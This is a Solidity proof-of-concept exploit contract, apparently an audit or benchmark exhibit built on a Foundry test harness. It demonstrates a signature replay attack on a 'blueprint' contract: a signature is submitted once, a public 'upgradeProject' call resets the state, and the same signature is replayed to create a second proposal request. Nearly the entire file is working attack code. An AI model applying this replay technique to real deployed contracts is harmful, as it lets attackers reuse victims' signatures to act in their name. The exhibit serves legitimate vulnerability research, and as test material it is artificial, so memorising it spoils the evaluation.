// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_211_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address attacker = address(0xBEEF);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(123));
        string memory rec = "base64RecParam";
        string memory url = "https://example.com";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // First submission by relayer using owner's signature
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);
        bytes32 firstReq = blueprint.getLatestProposalRequestID(signer);
        assertTrue(firstReq != bytes32(0), "first request failed");

        // Reset proposal ID via public upgradeProject
        vm.prank(attacker);
        blueprint.upgradeProject(pid);

        // Replay the exact same signature and parameters
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndProposalRequestWithSig.selector,
                pid, rec, url, sig
            )
        );
        assertTrue(ok, "replay did not succeed");
        assertEq(blueprint.totalProposalRequest(), 2, "proposal count not incremented");
    }
}
